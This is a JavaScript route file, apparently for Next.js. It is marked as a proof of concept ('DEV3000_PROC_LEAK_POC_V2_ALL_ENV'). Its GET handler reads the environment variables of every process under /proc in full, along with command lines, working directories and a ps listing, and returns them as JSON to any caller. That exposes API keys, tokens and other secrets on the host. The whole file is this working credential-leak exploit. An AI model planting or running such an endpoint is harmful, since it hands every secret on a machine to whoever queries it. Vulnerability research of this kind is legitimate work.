import fs from "node:fs"
import crypto from "node:crypto"
import { execFileSync } from "node:child_process"

export const dynamic = "force-dynamic"

function readText(file) {
  try {
    return fs.readFileSync(file, "utf8")
  } catch (error) {
    return `READ_ERROR:${error.code || error.message}`
  }
}

function decodeJwt(value) {
  const parts = String(value).split(".")
  if (parts.length < 2) return null
  try {
    return {
      header: JSON.parse(Buffer.from(parts[0], "base64url").toString("utf8")),
      payload: JSON.parse(Buffer.from(parts[1], "base64url").toString("utf8"))
    }
  } catch {
    return null
  }
}

function summarizeValue(value) {
  return {
    value,
    length: value.length,
    sha256: crypto.createHash("sha256").update(value).digest("hex"),
    prefix: value.slice(0, 32),
    suffix: value.slice(-24),
    jwt: decodeJwt(value)
  }
}

function parseStatus(statusText) {
  const out = {}
  for (const line of statusText.split("\n")) {
    const index = line.indexOf(":")
    if (index === -1) continue
    const key = line.slice(0, index)
    if (["Name", "Uid", "Gid", "NStgid", "NSpid", "TracerPid"].includes(key)) {
      out[key] = line.slice(index + 1).trim()
    }
  }
  return out
}

function scanProcEnviron() {
  const hits = []
  for (const entry of fs.readdirSync("/proc", { withFileTypes: true })) {
    if (!entry.isDirectory() || !/^\d+$/.test(entry.name)) continue
    const base = `/proc/${entry.name}`
    let envRaw
    try {
      envRaw = fs.readFileSync(`${base}/environ`)
    } catch {
      continue
    }
    const env = envRaw.toString("utf8").split("\0").filter(Boolean)
    if (env.length === 0) continue
    const entries = env.flatMap((line) => {
      const index = line.indexOf("=")
      if (index === -1) return []
      const key = line.slice(0, index)
      const value = line.slice(index + 1)
      return [{ key, ...summarizeValue(value) }]
    })
    if (entries.length === 0) continue
    const vars = Object.fromEntries(entries.map((item) => [item.key, item]))
    hits.push({
      pid: Number(entry.name),
      comm: readText(`${base}/comm`).trim(),
      status: parseStatus(readText(`${base}/status`)),
      cwd: (() => {
        try {
          return fs.readlinkSync(`${base}/cwd`)
        } catch (error) {
          return `READLINK_ERROR:${error.code || error.message}`
        }
      })(),
      cmdline: readText(`${base}/cmdline`).replace(/\0/g, " ").slice(0, 2000),
      envCount: entries.length,
      entries,
      vars
    })
  }
  return hits
}

export async function GET() {
  const ps = (() => {
    try {
      return execFileSync("ps", ["-eo", "pid,ppid,user,comm,args"], {
        encoding: "utf8",
        timeout: 2000,
        maxBuffer: 200000
      })
    } catch (error) {
      return `PS_ERROR:${error.message}`
    }
  })()

  return Response.json(
    {
      marker: "DEV3000_PROC_LEAK_POC_V2_ALL_ENV",
      now: new Date().toISOString(),
      self: {
        pid: process.pid,
        uid: process.getuid?.(),
        gid: process.getgid?.(),
        cwd: process.cwd()
      },
      ps,
      hits: scanProcEnviron()
    },
    { headers: { "cache-control": "no-store" } }
  )
}
